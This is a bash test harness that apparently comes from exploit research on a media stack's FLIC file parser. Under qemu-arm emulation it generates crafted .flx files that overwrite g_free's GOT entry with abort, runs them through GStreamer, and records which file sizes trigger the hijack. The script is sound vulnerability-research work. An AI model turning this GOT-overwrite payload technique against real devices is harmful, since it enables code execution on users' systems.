#!/usr/bin/env bash
# Reproduce the filesrc/blocksize boundary for the stock USB FLIC path.
#
# Uses the extracted AFS 130_026_001 binaries and the qemu-arm-static harness
# assets created by exploit/flic_stock/run_tests.sh (patched gst-launch-hf and
# GStreamer registry under /tmp/flic-stock-tests).  It never touches hardware
# or the repository's exploit files.
#
# Expected result:
#   hijack_pre178.flx  4078 bytes -> exit 0, no abort (frames not decoded)
#   hijack_pre179.flx  4100 bytes -> exit 134 (SIGABRT from g_free hijack)
#
# The hijack payload replaces g_free@got with abort@plt; SIGABRT therefore
# proves that a FLIC frame after the 128-byte header was decoded.
set -uo pipefail

HERE=$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)
REPO=$(cd "$HERE/../../.." && pwd)
RESEARCH=$(cd "$HERE/.." && pwd)
AFS=${AFS:-"$REPO/extract/afs_root/1410191851/app_fs/media"}
EV=${EV:-"$REPO/extract/evfs_root/1608752697/ev_fs"}
QEMU=${QEMU:-qemu-arm-static}
GST=${GST:-/tmp/flic-stock-tests/gst-launch-hf}
REG=${REGISTRY:-/tmp/flic-stock-tests/registry.bin}
OUT=${OUT:-"$RESEARCH/evidence"}
WORK=${WORK:-"$RESEARCH/work/boundary"}
GEN="$REPO/exploit/flic_stock/flic_stock.py"

for f in "$GST" "$REG" "$AFS/bin/gst-launch-0.10"; do
    [ -e "$f" ] || { echo "missing prerequisite: $f (run exploit/flic_stock/run_tests.sh once)" >&2; exit 2; }
done
mkdir -p "$OUT" "$WORK"

run_one() {
    local n="$1"
    local file="$WORK/hijack_pre$n.flx"
    local log="$WORK/pre$n.log"
    local rc
    python3 "$GEN" --out "$file" --pre-frames "$n" hijack \
        --main "$GST" --got-symbol g_free --target-symbol abort >/dev/null 2>&1 || {
        echo "payload generation failed for pre-frames=$n" >&2; return 2; }
    local size; size=$(stat -c%s "$file")
    timeout 20 env -i PATH="$PATH" HOME=/tmp "$QEMU" -L "$EV" \
        -E "LD_LIBRARY_PATH=$AFS/lib:$EV/lib:$EV/usr/lib" \
        -E "GST_PLUGIN_PATH=$AFS/lib/gstreamer-0.10" \
        -E "GST_REGISTRY=$REG" \
        "$GST" filesrc location="$file" ! decodebin2 ! fakesink >"$log" 2>&1
    rc=$?
    printf 'pre-frames=%s size=%s rc=%s eos=%s\n' "$n" "$size" "$rc" \
        "$(grep -ac 'Got EOS' "$log" || true)"
    return 0
}

run_one 178 | tee "$OUT/blocksize_boundary.txt"
run_one 179 | tee -a "$OUT/blocksize_boundary.txt"
cp "$WORK/hijack_pre178.flx" "$OUT/hijack_pre178_4078B.flx"
cp "$WORK/hijack_pre179.flx" "$OUT/hijack_pre179_4100B.flx"
cp "$WORK/pre178.log" "$OUT/blocksize_pre178.log"
cp "$WORK/pre179.log" "$OUT/blocksize_pre179.log"
